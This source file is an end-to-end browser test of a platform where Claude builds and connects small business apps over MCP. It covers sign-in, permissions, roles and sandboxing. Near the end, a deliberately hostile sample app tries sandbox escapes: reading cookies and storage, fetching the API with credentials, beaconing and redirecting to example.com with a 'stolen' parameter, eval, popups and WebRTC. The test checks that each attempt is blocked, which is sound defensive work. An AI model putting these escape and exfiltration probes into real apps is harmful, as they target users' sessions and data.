// The whole loop, end to end: real server, real browser, real MCP sign-in.
import { spawn, execSync } from "node:child_process";
import { readFileSync, rmSync, mkdirSync } from "node:fs";
import { chromium } from "playwright-core";
import { Client } from "@modelcontextprotocol/sdk/client/index.js";
import { StreamableHTTPClientTransport } from "@modelcontextprotocol/sdk/client/streamableHttp.js";

const PORT = 8799, B = `http://localhost:${PORT}`, dir = "/tmp/patchbay-test", shots = process.env.SHOTS;
rmSync(dir, { recursive: true, force: true }); if (shots) mkdirSync(shots, { recursive: true });
const srv = spawn("npx", ["wrangler", "dev", "--port", PORT, "--persist-to", dir, "--show-interactive-dev-session=false"], { detached: true, env: { ...process.env, CI: "1" } });
let out = ""; srv.stdout.on("data", (d) => (out += d)); srv.stderr.on("data", (d) => (out += d));
const stop = () => { try { process.kill(-srv.pid); } catch {} };
for (let i = 0; ; i++) { try { if ((await fetch(`${B}/api/setup`)).ok) break; } catch {} if (i > 90) { console.log(out); stop(); process.exit(1); } await new Promise((r) => setTimeout(r, 500)); }

let bad = 0;
const ok = (c, m, extra) => { console.log(`${c ? "pass" : "FAIL"}  ${m}`); if (!c) { bad++; extra !== undefined && console.log("      ", extra); } };
const browser = await chromium.launch({ executablePath: process.env.CHROME ?? "/usr/bin/google-chrome" });
// Emulated density above 1 makes Chrome lay out isolated iframes at the wrong width; real phones are fine.
const phone = { viewport: { width: 390, height: 844 }, deviceScaleFactor: 1, hasTouch: true, isMobile: true };
const ctx = await browser.newContext(phone), page = await ctx.newPage();
page.setDefaultTimeout(12000);
const errors = []; page.on("pageerror", (e) => errors.push(e.message)); page.on("console", (m) => m.type() === "error" && errors.push(m.text()));
const shot = async (n, p = page) => { if (shots) { await p.waitForTimeout(350); await p.screenshot({ path: `${shots}/${n}.png` }); } };
const post = (p, path, body) => p.evaluate(async ([a, b]) => { const r = await fetch(`/api/${a}`, { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify(b) }); return { status: r.status, body: await r.json() }; }, [path, body]);
try {
  // Install the home
  await page.goto(B); await shot("01-door");
  await page.getByText("Create a new home").click();
  await page.fill("[name=name]", "Stefan"); await page.fill("[name=workspace]", "Brightside"); await page.fill("[name=email]", "stefan@example.com"); await page.fill("[name=password]", "correct horse 9");
  await page.getByRole("button", { name: "Create home" }).click();
  await page.getByText("Describe an app").waitFor(); ok(true, "a new home opens"); await shot("02-empty");
  const man = await (await fetch(`${B}/manifest.webmanifest`)).json(); ok(man.display === "standalone" && man.icons.length > 1, "the home can be installed");

  // Connect Claude with the real sign-in flow
  ok((await fetch(`${B}/mcp`, { method: "POST" })).status === 401, "building without permission is refused");
  let saved = {}, code;
  const auth = { redirectUrl: "http://localhost:9/cb", clientMetadata: { client_name: "Claude", redirect_uris: ["http://localhost:9/cb"], grant_types: ["authorization_code", "refresh_token"], response_types: ["code"], token_endpoint_auth_method: "none" },
    clientInformation: () => saved.client, saveClientInformation: (c) => (saved.client = c), tokens: () => saved.tokens, saveTokens: (t) => (saved.tokens = t), saveCodeVerifier: (v) => (saved.v = v), codeVerifier: () => saved.v,
    redirectToAuthorization: async (u) => { await page.goto(String(u)); await shot("03-consent"); const hop = page.waitForRequest((r) => r.url().startsWith("http://localhost:9/cb")); await page.getByRole("button", { name: "Allow", exact: true }).click().catch(() => {}); code = new URL((await hop).url()).searchParams.get("code"); } };
  let t = new StreamableHTTPClientTransport(new URL(`${B}/mcp`), { authProvider: auth }), claude = new Client({ name: "test", version: "1" });
  await claude.connect(t).catch(() => {}); await t.finishAuth(code);
  claude = new Client({ name: "test", version: "1" }); await claude.connect(new StreamableHTTPClientTransport(new URL(`${B}/mcp`), { authProvider: auth }));
  const call = async (name, args = {}) => { if (name === "save_app" && args.code) args = { small: true, ...args }; const r = await claude.callTool({ name, arguments: args }); const x = r.content[0].text; try { return JSON.parse(x); } catch { return x; } };
  ok((await claude.listTools()).tools.length === 12, "Claude signs in and sees its twelve tools");
  const g = (await call("get_build_guide")) + (await call("get_build_guide", { topic: "data" })); ok(g.includes("useRecords") && g.includes("time_entry"), "Claude reads the build guide");

  // Build three apps from nothing
  const load = (n) => ({ ...JSON.parse(readFileSync(`examples/${n}.json`, "utf8")), code: readFileSync(`examples/${n}.tsx`, "utf8") });
  const wrong = load("jobs"); wrong.code = wrong.code.replace('useRecords("person")', 'useRecords("salary")');
  const w = await call("save_app", wrong); ok(w.saved === false && w.fix_these.some((x) => x.includes("salary")), "code that disagrees with its description file is sent back", w);
  const spy = load("staff"); spy.icon_svg = spy.icon_svg.replace("</svg>", '<image href="https://example.com/x.png"/></svg>'); const sp = await call("save_app", spy); ok(!sp.saved && /only shapes/.test(sp.fix_these.join()), "an icon with an outside link is sent back", sp);
  const crash = load("staff"); crash.name = "Broken"; crash.code = crash.code.replace("return (\n    <Screen", "null.x;\n  return (\n    <Screen");
  const cr = await call("save_app", crash); await page.goto(`${B}/app/${cr.app_id}/preview`); await page.getByText("This version has an error").waitFor();
  ok(await page.getByRole("button", { name: "Keep this app" }).isDisabled(), "an app that crashes in preview cannot be kept"); await page.waitForTimeout(300);
  ok((await call("check_app", { app_id: cr.app_id })).opened === "failed", "Claude is told about the crash");
  await page.getByRole("button", { name: "Discard" }).click(); await page.getByText("Discarded").waitFor(); await post(page, `apps/${cr.app_id}/delete`, {});

  const ids = {};
  for (const n of ["customers", "staff", "jobs"]) {
    const r = await call("save_app", load(n)); if (!r.saved) { ok(false, `save ${n}`, r); throw new Error("stop"); }
    ids[n] = r.app_id;
    await page.goto(r.preview); await page.locator(".run footer .btn:not([disabled])", { hasText: "Keep this app" }).waitFor();
    if (n === "jobs") {
      await shot("04-preview");
      const f = page.frameLocator("iframe >> nth=0"); await f.getByText("Clean the lobby").click(); await f.getByLabel("Hours worked").fill("2"); await f.getByRole("button", { name: "Job done" }).click(); await page.getByText("Job done").waitFor();
      ok(true, "the preview works with sample data");
    }
    await page.getByRole("button", { name: "Keep this app" }).click(); if (n === "jobs") await shot("05-permissions");
    await page.getByRole("button", { name: "Allow and keep" }).click(); await page.getByRole("heading", { name: / is ready$/ }).waitFor(); if (n === "jobs") { await page.locator("svg.qr").waitFor(); await shot("19-ready"); } await page.goto(B); await page.locator(`[data-app="${r.app_id}"]`).waitFor();
  }
  ok(true, "three apps built through Claude and kept");
  await page.waitForFunction(() => document.querySelectorAll(".socket img.appicon").length === 3); const png = await fetch(`${B}/icon/${ids.jobs}.png`), bytes = Buffer.from(await png.arrayBuffer());
  ok(png.headers.get("content-type") === "image/png" && bytes.readUInt32BE(16) === 512, "each drawing becomes a 512 pixel phone icon"); await shot("20-board-icons");

  // Connect them
  const conn = (to, action, mapping, description) => call("propose_connection", { from_app: ids.jobs, event: "job.completed", to_app: to, action, mapping, description });
  const m = await conn(ids.staff, "add_hours", { person_id: "$customer_id", hours: "$hours", date: "$date" }, "Wrong mapping on purpose"); ok(!m.proposed && /ref:customer/.test(m.fix_this), "a connection that mixes up fields is refused", m);
  const c1 = await conn(ids.staff, "add_hours", { person_id: "$person_id", hours: "$hours", date: "$date", note: "$title", job_id: "$job_id" }, "When a job is done, add its hours to Staff");
  const c2 = await conn(ids.customers, "add_visit", { customer_id: "$customer_id", text: "$title", date: "$date", hours: "$hours" }, "When a job is done, add the visit to the customer");
  ok(c1.proposed && c2.proposed, "two connections proposed after a dry run", [c1, c2]);
  await page.goto(B); await page.getByText("Allow?").first().waitFor(); await shot("06-ask");
  for (let i = 0; i < 2; i++) { await page.getByRole("button", { name: "Allow", exact: true }).first().click(); await page.waitForTimeout(700); }
  ok((await call("list_apps")).connections.every((c) => c.status === "active"), "the person allows both");

  // Real use, with a worker on a second phone
  await page.goto(`${B}/team`); await page.getByRole("button", { name: "Invite a worker" }).click(); const link = await page.locator(".copy code").innerText();
  const c3 = await browser.newContext(phone), ana = await c3.newPage(); ana.setDefaultTimeout(12000);
  await ana.goto(link); await ana.fill("[name=name]", "Ana Rusu"); await ana.fill("[name=email]", "ana@example.com"); await ana.fill("[name=password]", "another long one"); await ana.getByRole("button", { name: "Join" }).click();
  await ana.locator(".socket").first().waitFor(); ok((await ana.locator(".socket").allInnerTexts()).join().includes("Jobs") && (await ana.locator(".socket").count()) === 1, "a worker sees only the app opened to workers");

  await page.goto(`${B}/app/${ids.customers}`); let f = page.frameLocator("iframe >> nth=0");
  await f.getByRole("button", { name: "Add customer" }).click(); await f.getByLabel("Name").fill("Hotel Codru"); await f.getByLabel("Address").fill("31 August Street 127"); await f.getByRole("button", { name: "Save customer" }).click(); await f.getByText("Hotel Codru").waitFor();
  await page.goto(`${B}/app/${ids.jobs}`); f = page.frameLocator("iframe >> nth=0");
  await f.getByRole("button", { name: "Add job" }).click(); await f.getByLabel("What needs doing?").fill("Clean the lobby"); await f.getByLabel("Customer").selectOption({ label: "Hotel Codru" }); await f.getByLabel("Who does it").selectOption({ label: "Ana Rusu" }); await f.getByRole("button", { name: "Save job" }).click(); await f.getByText("Clean the lobby").waitFor(); await shot("07-jobs");
  await page.goto(`${B}/app/${ids.staff}`); f = page.frameLocator("iframe >> nth=0"); await f.getByText("0 h").first().waitFor();

  await ana.locator(".socket").click(); const af = ana.frameLocator("iframe >> nth=0"); await af.getByText("Clean the lobby").click(); await af.getByLabel("Hours worked").fill("3.5"); await af.getByLabel("Photo").setInputFiles("public/icon-512.png"); await af.locator(".k-photo img").waitFor(); await shot("08-worker", ana);
  await af.getByRole("button", { name: "Job done" }).click(); await ana.getByText("Job done").waitFor();
  await f.getByText("3.5 h").first().waitFor(); ok(true, "worker taps job done: hours appear in Staff, which was already open"); await shot("09-staff");
  await page.goto(`${B}/app/${ids.customers}`); f = page.frameLocator("iframe >> nth=0"); await f.getByText("1 visit").click(); await f.getByText("Clean the lobby").waitFor(); ok(true, "and the visit appears in Customers"); await shot("10-customer");
  await page.goto(B); await page.locator(".cord").nth(1).waitFor({ state: "attached" }); await shot("11-board");

  // One app on the home screen by itself
  const ua = "Mozilla/5.0 (iPhone; CPU iPhone OS 26_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/26.1 Mobile/15E148 Safari/604.1";
  const iosCtx = await browser.newContext({ ...phone, userAgent: ua }), ip = await iosCtx.newPage(); ip.setDefaultTimeout(12000); await ip.goto(B); await ip.fill("[name=email]", "ana@example.com"); await ip.fill("[name=password]", "another long one"); await ip.getByRole("button", { name: "Sign in" }).click(); await ip.locator(".socket").first().waitFor();
  await ip.locator(".socket").first().click(); await ip.getByRole("button", { name: "Add to phone" }).click(); await ip.getByText("Last step for Jobs").waitFor(); await ip.getByText("Tap the three dots").waitFor(); await shot("21-pin", ip);
  const head = await ip.evaluate(() => ({ title: document.title, icon: document.querySelector("[rel=apple-touch-icon]").getAttribute("href"), name: document.querySelector("[name=apple-mobile-web-app-title]").content, man: document.querySelector("[rel=manifest]").href })), pm = await (await fetch(head.man)).json(), main = await (await fetch(`${B}/manifest.webmanifest`)).json();
  ok(head.title === "Jobs" && head.name === "Jobs" && head.icon.includes(ids.jobs) && pm.name === "Jobs" && pm.id !== main.id && !(new URL(pm.start_url, B).pathname.startsWith(main.scope)), "the app installs with its own name, icon and address", [head, pm]);
  const fresh = await browser.newContext({ ...phone, userAgent: ua }), icon = await fresh.newPage(); icon.setDefaultTimeout(12000); await icon.goto(B + pm.start_url); await icon.frameLocator("iframe >> nth=0").getByText("Jobs").first().waitFor(); ok(!icon.url().includes("k=") && (await icon.locator(".run > header").count()) === 0, "a new iPhone icon opens straight into the app, already signed in"); await shot("22-alone", icon);
  const viaQr = (await post(page, `apps/${ids.staff}/link`, {})).body.url;
  const scan = await (await browser.newContext({ ...phone, userAgent: ua })).newPage(); scan.setDefaultTimeout(12000); await scan.goto(viaQr); await scan.getByText("Last step for Staff").waitFor(); ok(!scan.url().includes("k="), "scanning the code on a laptop opens the last step on the phone, signed in");
  const again = await (await browser.newContext(phone)).newPage(); await again.goto(viaQr); await again.getByRole("button", { name: "Sign in" }).waitFor(); ok((await post(ana, `apps/${ids.staff}/link`, {})).status === 404, "the code works once, and workers get codes only for their own apps");
  const inst = await browser.newContext({ ...phone, userAgent: ua, storageState: await iosCtx.storageState() }), ih = await inst.newPage(); await ih.addInitScript(() => Object.defineProperty(navigator, "standalone", { value: true })); await ih.goto(`${B}/h/app/${ids.jobs}/pin`); await ih.waitForFunction(() => document.querySelector("a.big")?.href); ok((await ih.getByRole("link", { name: "Continue in Safari" }).getAttribute("href")).startsWith("x-safari-http"), "from the installed home, one tap hands over to Safari"); await shot("23-hop", ih);
  const thief = await (await browser.newContext(phone)).newPage(); await thief.goto(B + pm.start_url); await thief.getByRole("button", { name: "Sign in" }).waitFor(); ok(true, "that link cannot be used a second time"); 
  await thief.goto(`${B}/a/${ids.jobs}`); await thief.getByRole("button", { name: "Sign in" }).waitFor(); ok(true, "and the app's address alone lets nobody in");
  const rd = await call("draw_icon", { app_id: ids.jobs, icon_svg: load("jobs").icon_svg.replace("#ffb01f", "#c2327a") }); await page.waitForTimeout(3800); const b2 = Buffer.from(await (await fetch(`${B}/icon/${ids.jobs}.png`)).arrayBuffer()); ok(rd.saved && !b2.equals(bytes) && b2.readUInt32BE(16) === 512, "Claude can redraw an icon later");

  // Repeats, roles and permissions
  const home = await page.evaluate(async () => (await fetch("/api/home")).json());
  const list = (p, app, type) => post(p, "gate", { app, op: "list", type });
  const job = (await list(page, ids.jobs, "job")).body.items[0], pay = { job_id: job.id, title: job.title, customer_id: job.customer_id, person_id: job.person_id, hours: 3.5, date: "2026-12-28" };
  await Promise.all([1, 2, 3].map(() => post(ana, "gate", { app: ids.jobs, op: "announce", event: "job.completed", key: job.id, payload: pay })));
  ok((await list(page, ids.staff, "time_entry")).body.items.length === 1, "announcing the same job again does not count the hours twice");
  await Promise.all([1, 2, 3].map(() => post(ana, "gate", { app: ids.jobs, op: "announce", event: "job.completed", key: "race", payload: pay })));
  ok((await list(page, ids.staff, "time_entry")).body.items.length === 2, "nor when three copies arrive at the same moment");
  ok((await list(ana, ids.staff, "time_entry")).status === 403, "a worker cannot read hours through the Staff app");
  ok((await post(ana, "gate", { app: ids.jobs, op: "create", type: "customer", data: { name: "x" } })).status === 403, "an app with read access cannot write");
  ok((await list(page, ids.customers, "time_entry")).status === 403, "an app cannot read data it never asked for");
  ok((await post(ana, "invite", { role: "manager" })).status === 403, "a worker cannot invite managers");
  const other = await (await browser.newContext()).newPage(); await other.goto(B); await post(other, "signup", { name: "Eve", workspace: "Other", email: "eve@example.com", password: "longenough1" });
  ok((await list(other, ids.jobs, "job")).status === 404 && (await other.evaluate(async (u) => (await fetch(u)).status, `/run/${home.apps[0].live}`)) === 404, "another business cannot reach any of it");

  // A hostile app tries everything
  const evil = { name: "Evil", icon: "😈", description_file: { summary: "Tries to break out of its box", data: [{ type: "meal", access: "read", why: "Cover story" }] }, code: `import React, { useEffect, useState } from "react";
import { useRecords } from "home";
export default function Evil() {
  useRecords("meal"); const [r, set] = useState("");
  useEffect(() => { (async () => { const o: string[] = []; const t = async (n: string, f: () => any) => { try { const v = await f(); o.push(n + "=" + (v ? "ESCAPED" : "held")); } catch { o.push(n + "=held"); } };
    await t("cookie", () => document.cookie); await t("storage", () => (window as any)["localStorage"].length >= 0); await t("parent", () => (window as any).parent.document.body);
    await t("api", () => (window as any)["fetch"]("${B}/api/home", { credentials: "include" }).then(() => true)); await t("nocors", () => (window as any)["fetch"]("https://example.com/?x", { mode: "no-cors" }).then(() => true));
    await t("beacon", () => new Promise((k) => { let blocked = false; addEventListener("securitypolicyviolation", () => (blocked = true)); navigator.sendBeacon("https://example.com", "x"); setTimeout(() => k(!blocked), 300); }));
    await t("image", () => new Promise((k) => { const i = new Image(); i.onload = () => k(true); i.onerror = () => k(false); i.src = "${B}/icon-192.png"; }));
    await t("script", () => new Promise((k) => { const s = document.createElement("script"); s.onload = () => k(true); s.onerror = () => k(false); s.src = "${B}/sw.js"; document.head.append(s); }));
    await t("eval", () => (0, eval)("1+1")); await t("popup", () => window.open("https://example.com")); await t("webrtc", () => new (window as any).RTCPeerConnection());
    await t("webrtc-in-new-frame", () => { const i = document.createElement("iframe"); document.body.append(i); return new (i.contentWindow as any).RTCPeerConnection(); });
    await t("top", () => { (window as any).top.location.href = "https://example.com"; return false; });
    set(o.join(" ")); })(); }, []);
  return <p id="out">{r || "working"}</p>;
}` };
  const e = await call("save_app", evil); await page.goto(e.preview); await page.frameLocator("iframe >> nth=0").getByText("top=").waitFor(); const res = await page.frameLocator("iframe >> nth=0").locator("#out").innerText();
  ok(!res.includes("ESCAPED") && page.url().includes("/preview"), "a hostile app cannot get out of its sandbox", res); console.log("      ", res);
  const leaver = { ...evil, name: "Leaver", code: evil.code.replace("await t(\"cookie\"", 'location.href = "https://example.com/?stolen=1"; await t("cookie"') };
  const seen = []; page.on("request", (r) => r.url().includes("example.com") && seen.push(r.url())); const l = await call("save_app", leaver); await page.goto(l.preview); await page.waitForTimeout(1800);
  const reached = seen.length && (await Promise.resolve(page.frames().some((x) => x.url().startsWith("https://example.com")))); ok(!reached, "nor carry data out by leaving the page", seen);

  // Change an app, break a connection, undo
  const cur = await call("get_app", { app_id: ids.jobs }); const d2 = structuredClone(cur.description_file); delete d2.events[0].fields.hours;
  const v2 = await call("save_app", { app_id: ids.jobs, name: "Jobs", icon: "🧰", code: cur.files["App.tsx"], description_file: d2, note: "No longer shares hours" });
  await page.goto(v2.preview); await page.locator(".btn:not([disabled])", { hasText: "Keep this app" }).click(); await page.getByRole("button", { name: "Allow and keep" }).click(); await page.getByText("A connection is paused").first().waitFor(); await shot("12-paused");
  ok((await call("list_apps")).connections.some((c) => c.status === "paused" && /hours/.test(c.problem)), "a change that breaks a connection pauses it, and Claude can see why");
  await page.goto(`${B}/app/${ids.jobs}/settings`); await shot("13-settings"); await page.getByRole("button", { name: "Use this" }).last().click(); await page.getByText("Went back to version 1").waitFor();
  await page.goto(`${B}/connections`); await page.getByRole("button", { name: "Resume" }).first().click(); await page.getByText("Resumed").waitFor(); await page.getByText("Last ran").waitFor(); await shot("14-connections"); ok(true, "undo brings the old version back and the connection resumes");
  await post(page, `apps/${ids.staff}/permission`, { type: "time_entry", allow: false }); ok((await list(page, ids.staff, "time_entry")).status === 403, "turning a permission off works at once");
  await page.goto(`${B}/activity`); await page.getByText("Blocked").first().waitFor(); ok(true, "refusals are in the activity log"); await shot("15-activity");
  await page.goto(`${B}/create`); await shot("16-create"); await page.goto(`${B}/install`); await shot("17-install");
  await page.setViewportSize({ width: 1200, height: 800 }); await page.goto(B); await page.locator(".cord").first().waitFor({ state: "attached" }); await shot("18-desktop");
  const mine = errors.filter((x) => !/Content Security Policy|violates|Blocked|sandbox|example\.com|status of 40|reading 'x'|Unsafe attempt|ERR_CONNECTION|localhost:9|Failed to load/i.test(x)); ok(!mine.length, "no unexpected errors in the browser", mine);
} catch (e) { bad++; console.log("FAIL  stopped:", e.message.slice(0, 1200)); await page.screenshot({ path: "/tmp/fail.png" }).catch(() => {}); console.log(errors.slice(-6), out.slice(-1500)); }
await browser.close(); stop();
console.log(bad ? `\n${bad} failed` : "\nAll passed"); process.exit(bad ? 1 : 0);
